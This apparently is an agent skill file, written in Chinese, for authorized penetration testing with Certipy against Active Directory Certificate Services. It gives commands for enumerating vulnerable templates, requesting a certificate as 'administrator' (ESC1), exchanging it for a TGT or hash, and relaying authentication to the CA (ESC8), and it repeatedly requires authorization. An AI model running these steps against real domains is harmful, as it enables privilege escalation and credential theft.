---
name: certipy
description: 使用 Certipy 枚举 AD CS 模板与 CA 配置，验证 ESC 类证书滥用路径并按需申请/中继证书；每一步都要在授权范围内确认影响。
license: AGPL-3.0-only
---

# AD CS 枚举与证书滥用验证

适用版本：以 `pip:certipy-ad` 安装的 4.x 为准；`certipy -h` 与子命令 `find/req/auth/relay/ca` 参数随版本变化。 依据见 [固定版本来源](references/sources.md)。

## 调用准备

先读 [Artemis 调用约定](references/artemis.md)。准备域账号（普通账号即可做枚举）与 DC/CA 地址。`find` 只读；`req` 会真实签发证书，`relay` 会劫持认证流量，两者必须先确认授权与影响面。

## 参数与示例

| 参数 | 选择依据 |
| --- | --- |
| `find -u user@dom -p pass -dc-ip DC` | 枚举 CA/模板/权限（只读起点） |
| `-vulnerable -stdout` | 只列可滥用项并输出到终端 |
| `req -ca CA -template T -upn administrator` | 按模板申请证书（ESC1 类） |
| `auth -pfx cert.pfx -dc-ip DC` | 用证书换取 TGT/哈希 |
| `relay -target http://CA/certsrv/certfnsh.asp` | 中继（ESC8，需配合强制认证） |
| `account -u -p -dc-ip read/add` | 机器账号相关操作（add 会创建对象） |

```bash
certipy find -u alice@corp.example -p 'Passw0rd!' -dc-ip 192.0.2.10 -vulnerable -stdout
```

## 解释结果

`find` 输出里关注 `[!] Vulnerabilities` 段（ESC1/ESC8 等）、`Certificate Templates` 的 `Enrollee Supplies Subject`、`Client Authentication`、`Permissions`。结论必须给出模板名、CA 名与可利用条件。

## 故障与停止

- `LDAP bind failed`：核对账号格式（UPN vs DOMAIN\user）、时间同步与 DC 可达性
- `Template not found`：模板名大小写/显示名不一致，回到 `find` 输出核对
- 证书签发被拒：记录 CA 返回的错误码，说明权限或模板条件不满足
